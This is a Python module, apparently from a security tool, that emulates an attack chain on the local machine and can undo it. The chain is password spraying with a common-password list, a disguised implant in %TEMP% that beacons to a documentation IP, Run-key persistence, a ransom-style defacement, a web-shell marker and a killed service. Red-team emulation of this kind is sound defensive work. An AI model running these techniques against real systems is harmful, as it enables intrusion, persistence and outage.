"""Adversary emulation on the local machine (red team side). Benign, scoped and fully reversible.

What it really does on this host (current user only, no elevation, no exploits, no malware):
  1. Password spraying against the protected workload's /login (real HTTP requests, real access log)
  2. Drops an "implant" script in %TEMP% and launches it as a detached process
  3. The implant listens on 127.0.0.1:4444 and beacons (TCP SYN) to 203.0.113.66:8443 - a TEST-NET-3
     documentation address that is never routed, so no traffic leaves the network. It self-terminates after 30 min.
  4. Persistence: HKCU\\...\\Run value pointing at the implant
  5. Defaces the workload's index.html and drops a web-shell marker file (no executable code)
  6. Kills the workload process (service outage)
Cleanup (`cleanup()`) undoes every artifact regardless of what the defense did.
"""
from __future__ import annotations

import json
import os
import subprocess
import sys
import threading
import time
from pathlib import Path
from typing import Any

import psutil

from ..events import bus
from . import workload
from .probe import CREATE_NO_WINDOW, IS_WINDOWS

C2_IP = "203.0.113.66"
C2_PORT = 8443
IMPLANT_PORT = 4444
RUN_VALUE = "WinUpdateHelper"
RUN_KEY = r"Software\Microsoft\Windows\CurrentVersion\Run"
STAGING = Path(os.environ.get("TEMP", str(Path.home() / "AppData" / "Local" / "Temp"))) / "WinUpdateHelper"
IMPLANT = STAGING / "wuhelper.py"
STATE_FILE = workload.ROOT / "emulation.json"
SPRAY = ["Password1", "Welcome1", "Summer2026!", "admin", "P@ssw0rd", "Qwerty123", "Company123", "Spring2026!", "Letmein1",
         "Admin@123", "Passw0rd!", "Autumn2026!", "changeme", "Welcome2026", "Winter2025!", "123456", "Password123", "Hello123"]

IMPLANT_CODE = f'''# Emulated implant used by Aegis adversary emulation. Benign: no payload, no data access.
import socket, threading, time
DEADLINE = time.time() + 1800  # failsafe: exits after 30 minutes
def listener():
    srv = socket.socket(); srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    srv.bind(("127.0.0.1", {IMPLANT_PORT})); srv.listen(2); srv.settimeout(1.0)
    while time.time() < DEADLINE:
        try:
            c, _ = srv.accept(); c.close()
        except OSError:
            pass
threading.Thread(target=listener, daemon=True).start()
while time.time() < DEADLINE:
    s = socket.socket(); s.settimeout(4.0)
    try:
        s.connect(("{C2_IP}", {C2_PORT}))
    except OSError:
        pass
    finally:
        s.close()
    time.sleep(1.5)
'''

STEPS = [
    {"id": "spray", "title": "Password spraying against Operations Portal", "tactic": "Credential Access", "technique": "T1110.003"},
    {"id": "valid_account", "title": "Login with guessed weak credential", "tactic": "Initial Access", "technique": "T1078"},
    {"id": "implant", "title": "Stage and launch implant from %TEMP%", "tactic": "Execution", "technique": "T1059.006"},
    {"id": "c2", "title": f"Implant beacons to {C2_IP}:{C2_PORT}, listens on :{IMPLANT_PORT}", "tactic": "Command and Control", "technique": "T1071 / T1571"},
    {"id": "persistence", "title": f"Persistence via HKCU Run key '{RUN_VALUE}'", "tactic": "Persistence", "technique": "T1547.001"},
    {"id": "deface", "title": "Deface portal and drop web-shell marker", "tactic": "Impact", "technique": "T1491.001 / T1505.003"},
    {"id": "outage", "title": "Kill the portal service process", "tactic": "Impact", "technique": "T1489"},
]

_lock = threading.Lock()
_thread: threading.Thread | None = None


def _load() -> dict[str, Any]:
    try:
        return json.loads(STATE_FILE.read_text(encoding="utf-8"))
    except Exception:
        return {"status": "idle", "steps": [], "pids": []}


def _save(st: dict[str, Any]) -> None:
    STATE_FILE.parent.mkdir(parents=True, exist_ok=True)
    STATE_FILE.write_text(json.dumps(st, indent=2), encoding="utf-8")


def status() -> dict[str, Any]:
    st = _load()
    st["catalogue"] = STEPS
    st["implant_alive"] = bool(implant_pids())
    st["c2"] = f"{C2_IP}:{C2_PORT}"
    return st


def implant_pids() -> list[int]:
    needle = str(IMPLANT).lower()
    out = []
    for p in psutil.process_iter(["pid", "cmdline"]):
        try:
            if any(needle == (c or "").lower().strip('"') for c in (p.info.get("cmdline") or [])):
                out.append(p.info["pid"])
        except psutil.Error:
            continue
    return out


def _emit(st: dict[str, Any], step_id: str, status_: str, detail: str, data: dict[str, Any] | None = None) -> None:
    meta = next(s for s in STEPS if s["id"] == step_id)
    rec = {**meta, "status": status_, "detail": detail, "ts": time.time(), "data": data or {}}
    st["steps"] = [s for s in st["steps"] if s["id"] != step_id] + [rec]
    _save(st)
    bus.publish("emulation", {"run_id": st.get("run_id"), "step": rec, "status": st["status"]})
    bus.audit(f"[Adversary emulation] {meta['title']}: {detail}", kind="emulation", execution="host",
              data={"step": step_id, "technique": meta["technique"], **(data or {})})


def _set_run_key(command: str) -> None:
    import winreg
    with winreg.CreateKey(winreg.HKEY_CURRENT_USER, RUN_KEY) as k:
        winreg.SetValueEx(k, RUN_VALUE, 0, winreg.REG_SZ, command)


def _del_run_key() -> bool:
    if not IS_WINDOWS:
        return False
    import winreg
    try:
        with winreg.OpenKey(winreg.HKEY_CURRENT_USER, RUN_KEY, 0, winreg.KEY_SET_VALUE) as k:
            winreg.DeleteValue(k, RUN_VALUE)
        return True
    except OSError:
        return False


def _run(st: dict[str, Any], pace: float) -> None:
    try:
        # 1-2: password spraying, then the weak credential
        fails = sum(1 for pw in SPRAY if workload.try_login("admin", pw) == 401)
        _emit(st, "spray", "done", f"{fails} failed logins for 'admin' from 127.0.0.1", {"attempts": len(SPRAY), "failed": fails})
        time.sleep(pace)
        code = workload.try_login("admin", workload.INITIAL_PASSWORD)
        _emit(st, "valid_account", "done" if code == 200 else "failed", f"login returned HTTP {code}", {"status_code": code})
        time.sleep(pace)
        # 3-4: implant
        STAGING.mkdir(parents=True, exist_ok=True)
        IMPLANT.write_text(IMPLANT_CODE, encoding="utf-8")
        exe = getattr(sys, "_base_executable", None) or sys.executable
        flags = (0x00000008 | 0x00000200 | CREATE_NO_WINDOW) if IS_WINDOWS else 0  # DETACHED | NEW_GROUP | NO_WINDOW
        proc = subprocess.Popen([exe, "-I", str(IMPLANT)], cwd=str(STAGING), stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
                                stdin=subprocess.DEVNULL, creationflags=flags, close_fds=True)
        st["pids"] = [proc.pid]
        _emit(st, "implant", "done", f"implant PID {proc.pid} running from {IMPLANT}", {"pid": proc.pid, "path": str(IMPLANT)})
        time.sleep(max(pace, 2.0))
        _emit(st, "c2", "done", f"beaconing to {C2_IP}:{C2_PORT} (non-routable TEST-NET-3), listener 127.0.0.1:{IMPLANT_PORT}",
              {"c2": f"{C2_IP}:{C2_PORT}", "listener": IMPLANT_PORT})
        time.sleep(pace)
        # 5: persistence
        if IS_WINDOWS:
            _set_run_key(f'"{exe}" -I "{IMPLANT}"')
            _emit(st, "persistence", "done", f"HKCU\\{RUN_KEY}\\{RUN_VALUE} created", {"value": RUN_VALUE})
        else:
            _emit(st, "persistence", "skipped", "Run keys exist only on Windows")
        time.sleep(pace)
        # 6: defacement + web shell
        (workload.WWW / "index.html").write_text(
            "<html><body style='background:#000;color:#f33;font-family:monospace;text-align:center;padding-top:15%'>"
            "<h1>YOUR PORTAL HAS BEEN OWNED</h1><p>All files are encrypted. Contact us to recover.</p></body></html>", encoding="utf-8")
        (workload.WWW / "uploads").mkdir(exist_ok=True)
        (workload.WWW / "uploads" / "healthcheck.aspx").write_text(
            "<%-- Aegis emulation: web-shell marker file. Contains no executable code. --%>\n", encoding="utf-8")
        _emit(st, "deface", "done", "index.html replaced; uploads/healthcheck.aspx dropped", {"files": ["index.html", "uploads/healthcheck.aspx"]})
        time.sleep(pace)
        # 7: outage
        res = workload.stop()
        _emit(st, "outage", "done", f"portal process {res.get('pid')} terminated", res)
        st["status"] = "completed"
        st["ended"] = time.time()
        _save(st)
        bus.publish("emulation", {"run_id": st["run_id"], "status": "completed"})
    except Exception as e:  # noqa: BLE001
        st["status"] = "error"
        st["error"] = f"{e.__class__.__name__}: {e}"
        _save(st)
        bus.publish("emulation", {"run_id": st.get("run_id"), "status": "error", "error": st["error"]})


def start(pace: float = 2.5) -> dict[str, Any]:
    global _thread
    with _lock:
        if _thread and _thread.is_alive():
            raise ValueError("an emulation run is already in progress")
        if not workload.health().get("up"):
            workload.start()
        st = {"run_id": f"EMU-{time.strftime('%H%M%S')}", "status": "running", "started": time.time(), "steps": [], "pids": []}
        _save(st)
        bus.publish("emulation", {"run_id": st["run_id"], "status": "running"})
        bus.audit(f"Adversary emulation {st['run_id']} started on this host", kind="emulation", execution="host", data={"pace_s": pace})
        _thread = threading.Thread(target=_run, args=(st, pace), name="emulation", daemon=True)
        _thread.start()
        return st


def cleanup() -> dict[str, Any]:
    """Remove every emulation artifact (safety net, independent of the defense)."""
    killed = []
    for p in set(implant_pids() + _load().get("pids", [])):
        try:
            psutil.Process(p).kill()
            killed.append(p)
        except psutil.Error:
            pass
    key_removed = _del_run_key()
    staged = False
    if STAGING.exists():
        for _ in range(10):
            try:
                import shutil
                shutil.rmtree(STAGING)
                staged = True
                break
            except OSError:
                time.sleep(0.3)
    wl = workload.reset()
    st = _load()
    st.update({"status": "cleaned", "cleaned_at": time.time()})
    _save(st)
    out = {"killed": killed, "run_key_removed": key_removed, "staging_removed": staged, "workload": wl}
    bus.publish("emulation", {"run_id": st.get("run_id"), "status": "cleaned"})
    bus.audit("Adversary emulation artifacts cleaned up", kind="emulation", execution="host", data=out)
    return out
